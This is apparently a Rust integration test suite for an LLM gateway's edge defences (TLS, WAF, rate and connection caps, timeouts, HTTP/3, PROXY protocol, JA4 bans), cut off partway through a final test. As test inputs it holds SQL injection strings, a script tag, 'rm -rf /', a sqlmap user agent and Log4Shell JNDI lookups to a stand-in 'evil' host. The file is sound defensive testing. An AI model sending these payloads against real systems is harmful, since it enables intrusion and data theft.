//! Edge protections through real sockets: TLS, WAF, per-IP limits,
//! connection caps, slow-header timeouts, request validation.

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use tokio::io::{AsyncReadExt, AsyncWriteExt};
use wafi_auth::keys::{KeyStore, new_key};
use wafi_common::json;
use wafi_core::App;
use wafi_core::config::{Circuit, Config, Edge, Site, SiteKind, SiteRoute, Timeouts, Tls};
use wafi_core::ext::Gateway;
use wafi_core::public_router;
use wafi_core::waf::WafConfig;
use wafi_gateway::{Settings, build_parts};
use wafi_llm::node_table::{GatewayNode, NodeTable, RouteState};
use wafi_mock_llm::{AppState as MockState, Args as MockArgs};

fn repo(path: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join(path)
}

fn waf_config() -> WafConfig {
    WafConfig {
        crs: Some(repo("third_party/coreruleset")),
        semantic: false,
        before_crs: Vec::new(),
        rules: vec![],
    }
}

/// A security policy blocking what the WAF finds everywhere (the WAF's
/// mode is the policy's, #175).
fn blocking_policy() -> PathBuf {
    let dir = wafi_common::scratch::Scratch::dir("wafi-edge-policy");
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("policy.toml");
    std::fs::write(&path, "[defaults]\nwaf = { mode = \"block\" }\n").unwrap();
    // Kept for the test process's life: the gateway reads it as it starts.
    std::mem::forget(dir);
    path
}

fn config(edge: Edge, tls: Option<Tls>, waf: Option<WafConfig>) -> Config {
    let mut security = wafi_core::config::SecurityConfig::default();
    if waf.is_some() {
        security.policy_file = Some(blocking_policy());
    }
    Config {
        security,
        listen: "127.0.0.1:0".parse().unwrap(),
        tls,
        admin_listen: "127.0.0.1:0".parse().unwrap(),
        admin_token_file: "unused".into(),
        request_log: None,
        trust_loopback_forwarded_for: false,
        max_body_bytes: 64 * 1024,
        timeouts: Timeouts::default(),
        circuit: Circuit::default(),
        edge,
        waf,
        ..Config::default()
    }
}

struct Running {
    addr: SocketAddr,
    secret: String,
    _app: Arc<App>,
    gw: Arc<Gateway>,
}

async fn start(config: Config) -> Running {
    let (entry, secret) = new_key("edge", 10_000, 10_000_000, 64, None);
    let running = build_parts(Settings::new(config, KeyStore::from_entries(vec![entry]))).unwrap();
    let (gw, app) = (running.gateway.clone(), running.gateway.app.clone());
    // One mock backend so allowed requests can complete.
    let args = MockArgs {
        listen: "127.0.0.1:0".parse().unwrap(),
        model: "m".into(),
        api_key_file: None,
        ttft_ms: 5,
        tokens_per_second: 1000,
        default_max_tokens: 2,
        max_running: 16,
        node_id: "n".into(),
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let backend = listener.local_addr().unwrap();
    let mock = wafi_mock_llm::router(MockState::new(args, None));
    tokio::spawn(async move { wafi_http::router::serve(listener, mock).await.unwrap() });
    running
        .llm
        .nodes
        .update(NodeTable {
            version: 1,
            nodes: vec![GatewayNode {
                id: "n".into(),
                region: "r".into(),
                model: "m".into(),
                base_url: format!("http://{backend}"),
                state: RouteState::Ready,
            }],
        })
        .unwrap();
    let listener = std::net::TcpListener::bind(app.config.listen).unwrap();
    listener.set_nonblocking(true).unwrap();
    let addr = listener.local_addr().unwrap();
    // Never stopped: the sender lives for the test.
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    let (serve_app, serve_gw) = (app.clone(), gw.clone());
    tokio::spawn(async move {
        wafi_core::edge::serve_public(
            serve_app.clone(),
            wafi_core::public_service(serve_gw),
            listener,
            wafi_core::edge::tls_config(&serve_app).unwrap(),
            stopped,
        )
        .await
        .unwrap()
    });
    Running {
        addr,
        secret,
        _app: app,
        gw,
    }
}

fn chat_body() -> wafi_common::json::Value {
    json!({"model": "m", "messages": [{"role": "user", "content": "Refactor: SELECT * FROM t WHERE a='1' OR 1=1; <script>x()</script>; rm -rf /"}]})
}

#[tokio::test]
async fn tls_with_certificate_files() {
    let dir = wafi_common::scratch::Scratch::dir("wafi-tls");
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    let cert_pem = generated.cert.pem();
    std::fs::write(dir.join("cert.pem"), &cert_pem).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let running = start(config(
        Edge::default(),
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
            certificates: Vec::new(),
        }),
        None,
    ))
    .await;
    let client = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(cert_pem.as_bytes()).unwrap())
        .resolve("localhost", running.addr)
        .build()
        .unwrap();
    let url = format!("https://localhost:{}", running.addr.port());
    let resp = client.get(format!("{url}/healthz")).send().await.unwrap();
    assert_eq!(resp.status(), 200);
    assert!(
        resp.headers()["strict-transport-security"]
            .to_str()
            .unwrap()
            .contains("max-age")
    );
    let resp = client
        .post(format!("{url}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200);
    // Plain HTTP on the TLS port is refused.
    assert!(
        reqwest::get(format!("http://{}/healthz", running.addr))
            .await
            .is_err()
    );
    // Handshakes are counted by outcome, and the certificate's expiry shown.
    let sample = |metrics: &str, parts: &[&str]| -> Option<i64> {
        let line = metrics
            .lines()
            .find(|l| !l.starts_with('#') && parts.iter().all(|p| l.contains(p)))?;
        line.rsplit(' ').next()?.parse().ok()
    };
    let ok = [
        "wafi_gateway_tls_handshakes_total",
        "listener=\"https\"",
        "result=\"ok\"",
        "resumed=\"no\"",
        "version=\"1.3\"",
    ];
    let failed = [
        "wafi_gateway_tls_handshakes_total",
        "listener=\"https\"",
        "result=\"failed\"",
    ];
    for _ in 0..100 {
        if sample(&running._app.metrics.render(), &failed) > Some(0) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let metrics = running._app.metrics.render();
    assert!(sample(&metrics, &ok) >= Some(1), "{metrics}");
    assert!(sample(&metrics, &failed) >= Some(1), "{metrics}");
    let expiry = [
        "wafi_gateway_tls_certificate_expiry_seconds",
        "name=\"localhost\"",
        "source=\"files\"",
    ];
    assert!(sample(&metrics, &expiry) > Some(86_400), "{metrics}");
    std::fs::remove_dir_all(dir).unwrap();
}

#[tokio::test]
async fn waf_blocks_attacks_but_not_code_prompts() {
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let http = reqwest::Client::new();
    let base = format!("http://{}", running.addr);
    let resp = http
        .post(format!("{base}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(
        resp.status(),
        200,
        "code-heavy prompt must pass: {}",
        resp.text().await.unwrap()
    );

    let blocked = [
        http.get(format!("{base}/v1/models?id=1%27%20OR%20%271%27=%271"))
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("user-agent", "sqlmap/1.7")
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("x-api-version", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret),
        http.post(format!("{base}/v1/chat/completions"))
            .header("user-agent", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret)
            .json(&chat_body()),
    ];
    for request in blocked {
        let resp = request.send().await.unwrap();
        assert_eq!(resp.status(), 403);
        let body: wafi_common::json::Value = resp.json().await.unwrap();
        assert_eq!(body["error"]["code"], "blocked");
    }
}

#[tokio::test]
async fn validation_rejects_malformed_requests() {
    let running = start(config(Edge::default(), None, None)).await;
    let http = reqwest::Client::new();
    let url = format!("http://{}/v1/chat/completions", running.addr);
    let form = http
        .post(&url)
        .bearer_auth(&running.secret)
        .header("content-type", "text/plain")
        .body("x");
    assert_eq!(form.send().await.unwrap().status(), 415);
    let query = http
        .post(format!("{url}?debug=1"))
        .bearer_auth(&running.secret)
        .json(&chat_body());
    assert_eq!(query.send().await.unwrap().status(), 400);
    let mut huge = chat_body();
    huge["max_tokens"] = json!(10_000_000);
    let resp = http
        .post(&url)
        .bearer_auth(&running.secret)
        .json(&huge)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 400);
    let body: wafi_common::json::Value = resp.json().await.unwrap();
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("max_tokens")
    );
}

#[tokio::test]
async fn per_ip_request_budget() {
    let edge = Edge {
        requests_per_minute_per_ip: 3,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let url = format!("http://{}/healthz", running.addr);
    for _ in 0..3 {
        assert_eq!(reqwest::get(&url).await.unwrap().status(), 200);
    }
    let resp = reqwest::get(&url).await.unwrap();
    assert_eq!(resp.status(), 429);
    assert!(resp.headers().contains_key("retry-after"));
}

#[tokio::test]
async fn per_ip_connection_cap() {
    let edge = Edge {
        max_connections_per_ip: 2,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let _a = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let _b = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    tokio::time::sleep(Duration::from_millis(100)).await;
    let mut c = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    c.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n\r\n")
        .await
        .ok();
    let mut buf = [0u8; 64];
    let read = tokio::time::timeout(Duration::from_secs(2), c.read(&mut buf))
        .await
        .unwrap();
    assert!(
        matches!(read, Ok(0) | Err(_)),
        "third connection should be closed"
    );
}

#[tokio::test]
async fn slow_headers_are_cut_off() {
    let edge = Edge {
        header_read_timeout_ms: 300,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 256];
    let started = std::time::Instant::now();
    let read = tokio::time::timeout(Duration::from_secs(3), conn.read(&mut buf))
        .await
        .expect("server must close");
    assert!(started.elapsed() < Duration::from_secs(2));
    // hyper may answer 408 before closing; either way no request is served.
    let text = String::from_utf8_lossy(&buf[..read.unwrap_or(0)]).to_string();
    assert!(!text.contains("200 OK"), "{text}");
}

#[tokio::test]
async fn http2_clients_pass_the_waf() {
    // HTTP/2 carries the host in :authority, not a Host header; the WAF must
    // not mistake that for a host-less (suspicious) request.
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let stream = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let (mut sender, connection) = hyper::client::conn::http2::handshake(
        hyper_util::rt::TokioExecutor::new(),
        hyper_util::rt::TokioIo::new(stream),
    )
    .await
    .unwrap();
    tokio::spawn(connection);
    let request = |ua: &str| {
        hyper::Request::builder()
            .uri("http://llm.test/healthz")
            .header("user-agent", ua)
            .header("accept", "*/*")
            .body(http_body_util1::Empty::<bytes::Bytes>::new())
            .unwrap()
    };
    let ok = sender.send_request(request("curl/8.5.0")).await.unwrap();
    assert_eq!(ok.version(), hyper::Version::HTTP_2);
    assert_eq!(ok.status(), 200);
    let attack = sender.send_request(request("sqlmap/1.7")).await.unwrap();
    assert_eq!(
        attack.status(),
        403,
        "attacks over HTTP/2 are still blocked"
    );
}

/// An upstream with an endless download and a WebSocket echo.
async fn slot_upstream() -> SocketAddr {
    let endless = || async {
        let chunk = bytes::Bytes::from(vec![b'x'; 64 * 1024]);
        let stream =
            futures_util::stream::repeat_with(move || Ok::<_, std::io::Error>(chunk.clone()));
        wafi_http::Body::from_stream(stream)
    };
    let ws = |mut req: wafi_http::router::Request| async move {
        use futures_util::{SinkExt, StreamExt};
        use tokio_tungstenite::tungstenite::{
            Message, handshake::derive_accept_key, protocol::Role,
        };
        let key = req
            .headers()
            .get("sec-websocket-key")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_owned();
        let accept = derive_accept_key(key.as_bytes());
        let on_upgrade = req
            .extensions_mut()
            .remove::<wafi_http::server::h1::OnUpgrade>();
        tokio::spawn(async move {
            let Some(u) = on_upgrade else { return };
            let Ok(io) = u.upgraded().await else { return };
            let mut socket =
                tokio_tungstenite::WebSocketStream::from_raw_socket(io, Role::Server, None).await;
            while let Some(Ok(msg)) = socket.next().await {
                if let Message::Text(t) = msg {
                    let _ = socket.send(Message::Text(t)).await;
                }
            }
        });
        wafi_http_types::Response::builder()
            .status(wafi_http_types::StatusCode::SWITCHING_PROTOCOLS)
            .header(wafi_http_types::header::CONNECTION, "upgrade")
            .header(wafi_http_types::header::UPGRADE, "websocket")
            .header("sec-websocket-accept", accept)
            .body(wafi_http::Body::empty())
            .unwrap()
    };
    let router = wafi_http::router::Router::new()
        .route("/endless", wafi_http::router::get(endless))
        .route("/ws", wafi_http::router::get(ws));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move { wafi_http::router::serve(listener, router).await.unwrap() });
    addr
}

/// A proxy site for app.test, with short slot-holding limits.
async fn start_slots() -> Running {
    let edge = Edge {
        idle_timeout_ms: 500,
        send_timeout_ms: 500,
        websocket_idle_timeout_ms: 1_500,
        ..Edge::default()
    };
    let upstream = slot_upstream().await;
    start(Config {
        sites: vec![wafi_core::config::Site {
            name: "app".into(),
            hosts: vec!["app.test".into()],
            kind: wafi_core::config::SiteKind::proxy(),
            upstreams: vec![format!("http://{upstream}")],
            routes: vec![],
            max_body_bytes: None,
            ..Default::default()
        }],
        ..config(edge, None, None)
    })
    .await
}

/// Read until the server closes; `None` if it is still sending after
/// `limit`.
async fn read_to_close(conn: &mut tokio::net::TcpStream, limit: Duration) -> Option<usize> {
    let mut total = 0;
    let mut buf = vec![0u8; 256 * 1024];
    let deadline = tokio::time::Instant::now() + limit;
    loop {
        match tokio::time::timeout_at(deadline, conn.read(&mut buf)).await {
            Err(_) => return None,
            Ok(Ok(0)) | Ok(Err(_)) => return Some(total),
            Ok(Ok(n)) => total += n,
        }
    }
}

#[tokio::test]
async fn idle_http2_connections_are_closed() {
    // HTTP/2 clients answer the server's PINGs, so without an idle limit a
    // connection with no requests holds its slot forever.
    let running = start_slots().await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n\x00\x00\x00\x04\x00\x00\x00\x00\x00")
        .await
        .unwrap();
    let started = std::time::Instant::now();
    assert!(
        read_to_close(&mut conn, Duration::from_secs(5))
            .await
            .is_some(),
        "idle connection kept"
    );
    assert!(
        started.elapsed() >= Duration::from_millis(400),
        "closed before the idle limit"
    );
}

#[tokio::test]
async fn clients_that_stop_reading_are_cut_off() {
    let running = start_slots().await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /endless HTTP/1.1\r\nHost: app.test\r\n\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 1024];
    assert!(conn.read(&mut buf).await.unwrap() > 0);
    // Stop reading: the gateway's writes back up, then it gives up.
    tokio::time::sleep(Duration::from_secs(4)).await;
    assert!(
        read_to_close(&mut conn, Duration::from_secs(5))
            .await
            .is_some(),
        "the endless download was still flowing"
    );
}

#[tokio::test]
async fn websockets_live_while_they_talk() {
    use futures_util::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::Message;
    let running = start_slots().await;
    let mut request =
        tokio_tungstenite::tungstenite::client::IntoClientRequest::into_client_request(format!(
            "ws://{}/ws",
            running.addr
        ))
        .unwrap();
    request
        .headers_mut()
        .insert("host", "app.test".parse().unwrap());
    let (mut ws, response) = tokio_tungstenite::connect_async(request).await.unwrap();
    assert_eq!(response.status(), 101);
    // Messages every 400 ms for 3 s: past the request idle limit (0.5 s) and
    // the WebSocket one (1.5 s) in total, but never silent that long.
    for i in 0..8 {
        ws.send(Message::Text(format!("m{i}").into()))
            .await
            .unwrap();
        let reply = ws.next().await.unwrap().unwrap();
        assert_eq!(reply.into_text().unwrap().as_str(), format!("m{i}"));
        tokio::time::sleep(Duration::from_millis(400)).await;
    }
    // Silent past the WebSocket limit: closed.
    let closed = tokio::time::timeout(Duration::from_secs(5), ws.next()).await;
    assert!(
        matches!(
            closed,
            Ok(None) | Ok(Some(Err(_))) | Ok(Some(Ok(Message::Close(_))))
        ),
        "{closed:?}"
    );
}

#[tokio::test]
async fn banned_clients_are_refused_before_any_handshake() {
    let running = start(config(Edge::default(), None, None)).await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /healthz HTTP/1.1\r\nHost: x\r\n\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 256];
    assert!(
        conn.read(&mut buf).await.unwrap() > 0,
        "served before the ban"
    );
    running
        ._app
        .security
        .state
        .ban("127.0.0.1".parse().unwrap(), 60, "test")
        .await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let _ = conn
        .write_all(b"GET /healthz HTTP/1.1\r\nHost: x\r\n\r\n")
        .await;
    let read = tokio::time::timeout(Duration::from_secs(2), conn.read(&mut buf))
        .await
        .unwrap();
    assert!(matches!(read, Ok(0) | Err(_)), "banned client got {read:?}");
}

/// With `accept_proxy_protocol`, a load balancer's PROXY header, read before
/// TLS, gives the client the address that bans and per-IP caps act on; only
/// trusted proxies may connect.
#[tokio::test]
async fn a_trusted_proxys_header_gives_the_client_address() {
    let dir = wafi_common::scratch::Scratch::dir("wafi-proxy-protocol");
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    std::fs::write(dir.join("cert.pem"), generated.cert.pem()).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let mut roots = rustls::RootCertStore::empty();
    roots.add(generated.cert.der().clone()).unwrap();
    let client = tokio_rustls::TlsConnector::from(Arc::new(
        rustls::ClientConfig::builder_with_provider(Arc::new(
            rustls::crypto::aws_lc_rs::default_provider(),
        ))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(roots)
        .with_no_client_auth(),
    ));
    let edge = |trusted: &str| Edge {
        accept_proxy_protocol: true,
        trusted_proxies: vec![trusted.into()],
        max_connections_per_ip: 1,
        ..Edge::default()
    };
    let files = || {
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
            certificates: Vec::new(),
        })
    };
    // A connection from `ip` (through the proxy), its request answered 200;
    // the open stream, or None if refused.
    let connect = async |addr: SocketAddr, header: &str| {
        let mut tcp = tokio::net::TcpStream::connect(addr).await.unwrap();
        tcp.write_all(header.as_bytes()).await.ok()?;
        let name = "localhost".try_into().unwrap();
        let mut tls = client.connect(name, tcp).await.ok()?;
        tls.write_all(b"GET /healthz HTTP/1.1\r\nHost: localhost\r\n\r\n")
            .await
            .ok()?;
        let mut buf = [0u8; 12];
        tls.read_exact(&mut buf).await.ok()?;
        (&buf == b"HTTP/1.1 200").then_some(tls)
    };
    let from = |ip: &str| format!("PROXY TCP4 {ip} 127.0.0.1 40000 443\r\n");

    let running = start(config(edge("127.0.0.1/32"), files(), None)).await;
    let held = connect(running.addr, &from("203.0.113.7")).await;
    assert!(held.is_some(), "a trusted proxy's client is served");
    assert!(
        connect(running.addr, &from("203.0.113.7")).await.is_none(),
        "the cap is per client address"
    );
    assert!(connect(running.addr, &from("203.0.113.8")).await.is_some());
    let state = &running._app.security.state;
    state.ban("203.0.113.9".parse().unwrap(), 60, "test").await;
    assert!(connect(running.addr, &from("203.0.113.9")).await.is_none());
    assert!(
        connect(running.addr, "").await.is_none(),
        "a connection without the header is refused"
    );

    // The port 80 listener reads it too.
    let redirect = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    redirect.set_nonblocking(true).unwrap();
    let redirect_addr = redirect.local_addr().unwrap();
    tokio::spawn(wafi_core::edge::serve_redirect_with_app(
        running._app.clone(),
        redirect,
        443,
        None,
        std::future::pending(),
    ));
    let get = async |header: String| {
        let mut tcp = tokio::net::TcpStream::connect(redirect_addr).await.unwrap();
        tcp.write_all(format!("{header}GET / HTTP/1.1\r\nHost: localhost\r\n\r\n").as_bytes())
            .await
            .unwrap();
        let mut answer = Vec::new();
        let _ = tcp.read_to_end(&mut answer).await;
        String::from_utf8_lossy(&answer).into_owned()
    };
    assert!(get(from("203.0.113.8")).await.starts_with("HTTP/1.1 308"));
    assert_eq!(get(from("203.0.113.9")).await, "");
    assert_eq!(get(String::new()).await, "");

    // A peer that is not a trusted proxy is not believed, nor served.
    let other = start(config(edge("10.0.0.0/8"), files(), None)).await;
    assert!(connect(other.addr, &from("203.0.113.7")).await.is_none());
    assert!(connect(other.addr, "").await.is_none());
}

/// An HTTP/3 client trusting `cert`.
async fn h3_client(
    cert: rustls::pki_types::CertificateDer<'static>,
    server: SocketAddr,
) -> Result<h3::client::SendRequest<h3_quinn::OpenStreams, bytes::Bytes>, String> {
    Ok(h3_connect(cert, server).await?.0)
}

/// [`h3_client`], with its endpoint (to move it to another address).
async fn h3_connect(
    cert: rustls::pki_types::CertificateDer<'static>,
    server: SocketAddr,
) -> Result<
    (
        h3::client::SendRequest<h3_quinn::OpenStreams, bytes::Bytes>,
        quinn::Endpoint,
    ),
    String,
> {
    let mut roots = rustls::RootCertStore::empty();
    roots.add(cert).unwrap();
    let mut crypto = rustls::ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_root_certificates(roots)
    .with_no_client_auth();
    crypto.alpn_protocols = vec![b"h3".to_vec()];
    let quic = quinn::crypto::rustls::QuicClientConfig::try_from(crypto).unwrap();
    let mut endpoint = quinn::Endpoint::client("127.0.0.1:0".parse().unwrap()).unwrap();
    endpoint.set_default_client_config(quinn::ClientConfig::new(Arc::new(quic)));
    let conn = tokio::time::timeout(
        Duration::from_secs(5),
        endpoint.connect(server, "localhost").unwrap(),
    )
    .await
    .map_err(|_| "handshake timed out".to_string())?
    .map_err(|e| e.to_string())?;
    let (mut driver, send) = h3::client::new(h3_quinn::Connection::new(conn))
        .await
        .map_err(|e| e.to_string())?;
    let held = endpoint.clone();
    tokio::spawn(async move {
        let _ = std::future::poll_fn(|cx| driver.poll_close(cx)).await;
        drop(held);
    });
    Ok((send, endpoint))
}

struct Http3 {
    running: Running,
    udp: SocketAddr,
    cert: rustls::pki_types::CertificateDer<'static>,
    _dir: wafi_common::scratch::Scratch,
}

/// A gateway serving HTTPS and HTTP/3, the WAF blocking, its policy
/// blocking `/blocked`.
async fn start_h3() -> Http3 {
    start_h3_with(|_| {}).await
}

/// [`start_h3`] with `change` made to its configuration.
async fn start_h3_with(change: impl FnOnce(&mut Config)) -> Http3 {
    let dir = wafi_common::scratch::Scratch::dir("wafi-h3-edge");
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    std::fs::write(dir.join("cert.pem"), generated.cert.pem()).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let mut cfg = config(
        Edge::default(),
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
            certificates: Vec::new(),
        }),
        Some(waf_config()),
    );
    cfg.http3 = true;
    let policy = dir.join("policy.toml");
    std::fs::write(
        &policy,
        "[defaults]\nwaf = { mode = \"block\" }\n[[rules]]\nname = \"blocked\"\naction = \"block\"\nwhen = { path = [\"/blocked\"] }\n",
    )
    .unwrap();
    cfg.security.policy_file = Some(policy);
    change(&mut cfg);
    let running = start(cfg).await;
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let udp = socket.local_addr().unwrap();
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    let tls = wafi_core::edge::tls_config(&running._app).unwrap().unwrap();
    tokio::spawn(wafi_core::http3::serve(
        running._app.clone(),
        public_router(running.gw.clone()),
        socket,
        tls.config,
        stopped,
    ));
    Http3 {
        running,
        udp,
        cert: generated.cert.der().clone(),
        _dir: dir,
    }
}

/// A route's `max_body_bytes` holds over HTTP/3 too, where no length need
/// be declared.
#[tokio::test]
async fn a_routes_body_limit_holds_over_http3() {
    let upstream = {
        let router = wafi_http::router::Router::new()
            .fallback(|body: bytes::Bytes| async move { body.len().to_string() });
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move { wafi_http::router::serve(listener, router).await.unwrap() });
        format!("http://{addr}")
    };
    let h3s = start_h3_with(|config| {
        config.sites = vec![Site {
            name: "app".into(),
            hosts: vec!["localhost".into()],
            kind: SiteKind::proxy(),
            max_body_bytes: Some(4 << 10),
            upstreams: vec![upstream.clone()],
            routes: vec![SiteRoute {
                path: "/upload/".into(),
                upstreams: vec![upstream.clone()],
                max_body_bytes: Some(32 << 10),
                ..Default::default()
            }],
            ..Default::default()
        }];
    })
    .await;
    let mut h3 = h3_client(h3s.cert.clone(), h3s.udp).await.unwrap();
    for (path, size, status) in [
        ("/upload/a", 20_000, 200),
        ("/upload/a", 40_000, 413),
        ("/other", 5_000, 413),
    ] {
        let request = http1::Request::post(format!("https://localhost:{}{path}", h3s.udp.port()))
            .header("content-type", "application/x-www-form-urlencoded")
            .body(())
            .unwrap();
        let mut stream = h3.send_request(request).await.unwrap();
        // A refusal may end the stream while the body is still going.
        let body = bytes::Bytes::from(format!("q={}", "a ".repeat(size / 2)));
        if stream.send_data(body).await.is_ok() {
            stream.finish().await.ok();
        }
        let response = tokio::time::timeout(Duration::from_secs(10), stream.recv_response())
            .await
            .expect("answered")
            .unwrap();
        assert_eq!(response.status().as_u16(), status, "{path} {size}");
    }
}

#[tokio::test]
async fn http3_clients_carry_a_ja4_that_can_be_banned() {
    let h3s = start_h3().await;
    let app = &h3s.running._app;
    let mut h3 = h3_client(h3s.cert.clone(), h3s.udp).await.unwrap();
    let request = http1::Request::get(format!("https://localhost:{}/blocked", h3s.udp.port()))
        .body(())
        .unwrap();
    assert_eq!(h3_request(&mut h3, request, None).await.0, 403);
    let events = app.security.audit.recent(10, |e| e.action == "block");
    let ja4 = events[0]
        .ja4
        .clone()
        .expect("an HTTP/3 request has a JA4 fingerprint");
    assert!(ja4.starts_with("q13d"), "{ja4}");
    app.security.state.ban_ja4(&ja4, 60, "test").await;
    assert!(
        h3_client(h3s.cert.clone(), h3s.udp).await.is_err(),
        "a banned fingerprint got a QUIC connection"
    );
}

/// A stream not ended yet defers the WAF's body phase; a route that reads no
/// body judges the query all the same.
#[tokio::test]
async fn an_unended_http3_request_is_judged_by_its_query() {
    let h3s = start_h3().await;
    let mut h3 = h3_client(h3s.cert.clone(), h3s.udp).await.unwrap();
    for (query, status) in [
        ("q=1", 200),
        (
            "id=1%27%20OR%20%271%27%3D%271%20UNION%20SELECT%20password%20FROM%20users--",
            403,
        ),
    ] {
        let uri = format!("https://localhost:{}/healthz?{query}", h3s.udp.port());
        let request = http1::Request::get(uri).body(()).unwrap();
        // The headers only: the stream stays open.
        let mut stream = h3.send_request(request).await.unwrap();
        let response = tokio::time::timeout(Duration::from_secs(10), stream.recv_response())
            .await
            .expect("answered without the body")
            .unwrap();
        assert_eq!(response.status().as_u16(), status, "{query}");
        stream.finish().await.ok();
    }
}

#[tokio::test]
async fn a_client_that_moves_address_connects_again() {
    let h3s = start_h3().await;
    let (mut h3, endpoint) = h3_connect(h3s.cert.clone(), h3s.udp).await.unwrap();
    let get = || {
        http1::Request::get(format!("https://localhost:{}/healthz", h3s.udp.port()))
            .body(())
            .unwrap()
    };
    assert_eq!(h3_request(&mut h3, get(), None).await.0, 200);
    // Another port of the same address (a NAT rebinding): it goes on.
    endpoint
        .rebind(std::net::UdpSocket::bind("127.0.0.1:0").unwrap())
        .unwrap();
    assert_eq!(h3_request(&mut h3, get(), None).await.0, 200);
    // Another address: no request is taken as the handshake's address's;
    // the client makes a new connection, which is checked as any.
    endpoint
        .rebind(std::net::UdpSocket::bind("127.0.0.2:0").unwrap())
        .unwrap();
    let served = tokio::time::timeout(Duration::from_secs(5), async {
        let mut stream = h3.send_request(get()).await.ok()?;
        stream.finish().await.ok()?;
        Some(stream.recv_response().await.ok()?.status().as_u16())
    })
    .await
    .expect("refused, not left waiting");
    assert_eq!(served, None, "served under the old address");
}

async fn h3_request(
    send: &mut h3::client::SendRequest<h3_quinn::OpenStreams, bytes::Bytes>,
    request: http1::Request<()>,
    body: Option<&str>,
) -> (u16, http1::HeaderMap, String) {
    use bytes::Buf;
    let mut stream = send.send_request(request).await.unwrap();
    if let Some(body) = body {
        stream
            .send_data(bytes::Bytes::from(body.to_string()))
            .await
            .unwrap();
    }
    stream.finish().await.unwrap();
    let response = stream.recv_response().await.unwrap();
    let mut text = Vec::new();
    while let Some(mut chunk) = stream.recv_data().await.unwrap() {
        text.extend_from_slice(&chunk.copy_to_bytes(chunk.remaining()));
    }
    (
        response.status().as_u16(),
        response.headers().clone(),
        String::from_utf8_lossy(&text).into(),
    )
}

#[tokio::test]
async fn http3_serves_the_same_router() {
    let dir = wafi_common::scratch::Scratch::dir("wafi-h3");
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    let cert_pem = generated.cert.pem();
    std::fs::write(dir.join("cert.pem"), &cert_pem).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let mut cfg = config(
        Edge {
            idle_timeout_ms: 1_500,
            ..Edge::default()
        },
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
            certificates: Vec::new(),
        }),
